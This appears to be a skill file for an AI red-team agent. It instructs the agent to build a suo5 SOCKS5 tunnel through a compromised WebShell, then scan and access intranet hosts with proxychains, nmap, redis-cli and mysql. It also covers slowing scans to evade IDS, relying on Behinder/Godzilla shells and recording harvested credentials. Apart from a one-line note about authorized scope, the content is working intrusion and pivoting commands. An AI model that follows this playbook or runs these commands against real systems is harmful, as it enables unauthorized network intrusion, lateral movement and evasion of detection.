---
name: suo5-tunnel
description: Build a SOCKS5 tunnel over a WebShell/HTTP channel with suo5 to proxy intranet traffic out (the core intranet break-out tool)
whenToUse: Once a machine has been compromised (WebShell/RCE) and you need to enter the intranet for scanning and lateral movement
role: internal
enabled: true
---

# suo5 intranet tunnel

> **This is the only standard channel for breaking into the intranet**: after obtaining a WebShell/RCE you **must** first build a socks5 tunnel with suo5,
> register the tunnel in the database (`redteam_tunnel_add` kind=suo5) and prove with `redteam_session_check` that it actually works,
> and only then talk about intranet mapping and lateral movement. **Without a tunnel, do not hand-roll intranet probing scripts** - hand-rolling is slow and easily kills the entry point.
> The WebShell at the tunnel entry must be a Behinder/Godzilla shell (see skill `webshell-toolkit`), otherwise the operator cannot reuse it.

Binary: `$DSH_HOME/redteam/toolkit/suo5/suo5-linux-amd64` (v2.2.0, static Go, no dependencies)

## Building the tunnel
```bash
SUO5=$DSH_HOME/redteam/toolkit/suo5/suo5-linux-amd64

# 1) Use the WebShell as the tunnel endpoint (HTTP type)
$SUO5 -t "https://target.example.com/upload/x.jsp" -l 127.0.0.1:1080 -m socks5

# 2) When authentication is required
$SUO5 -t "https://target.example.com/upload/x.jsp" -l 127.0.0.1:1080 --auth user:pass

# 3) HTTP proxy only (some tools only support an http proxy)
$SUO5 -t "https://target.example.com/upload/x.jsp" -l 127.0.0.1:8081 -m http
```
Parameter cheat sheet: `-t` target shell URL, `-l` local listener, `-m socks5|http`, `--auth user:pass`, `-r` reconnect interval, `--debug` show traffic.

## Intranet operations through the tunnel
```bash
# curl over socks5
curl -s --socks5 127.0.0.1:1080 http://10.0.0.5:8080/ -I

# nmap must use -sT (full connect) + proxychains, or --proxies directly (newer versions)
proxychains4 -q nmap -sT -Pn -p 22,80,445,3389,3306,6379,8080 10.0.0.0/24 -oN runs/internal-nmap.txt

# Databases / middleware
proxychains4 -q redis-cli -h 10.0.0.6 -p 6379 info
proxychains4 -q mysql -h 10.0.0.7 -u root -p --connect-timeout=5

# Browser/API testing through the tunnel
curl -s --socks5 127.0.0.1:1080 "http://10.0.0.8:8080/api/user/1" -H "Cookie: JSESSIONID=..."
```

## Intranet scanning cadence (avoid alerts)
- First do `/24` liveness probing (`nmap -sn` through the tunnel or ICMP), then run common ports against the live hosts.
- Lower the rate to `-T2 --max-rate 50` to avoid tripping IDS.
- Register every newly discovered asset with `redteam_asset_add` (it creates the C-segment automatically per /24), tagged `provenance="active"`, `tool="suo5+nmap"`.

## Persisting to the database
- **Register it immediately once built (mandatory)**: `redteam_tunnel_add` (`kind=suo5`, `listen=127.0.0.1:1080`, `entry=<WebShell URL>`, `reach=<reachable netblocks>`, `command=<complete startup command>`), with `webshell_id` pointing at the matching WebShell record; then `redteam_session_check` measures connectivity for real, and only after status=active do you continue.
- The tunnel itself goes through `redteam_chain_add` (stage=pivot, detail holds the tunnel endpoint and local port).
- Every intranet asset, every successful login and every credential is persisted separately (asset/access/credential).
- When the tunnel drops use `redteam_tunnel_update` to mark it down; never leave a tunnel that "looks like it is running but is not reachable" for later roles to trip over.

## Notes
- Clean up the tunnel endpoint file afterwards as needed, restoring the target to its original state.
- Free public proxies are unsuitable for carrying a tunnel; suo5 goes through the target's own WebShell and needs no extra proxy.
- Use only within the authorized scope.
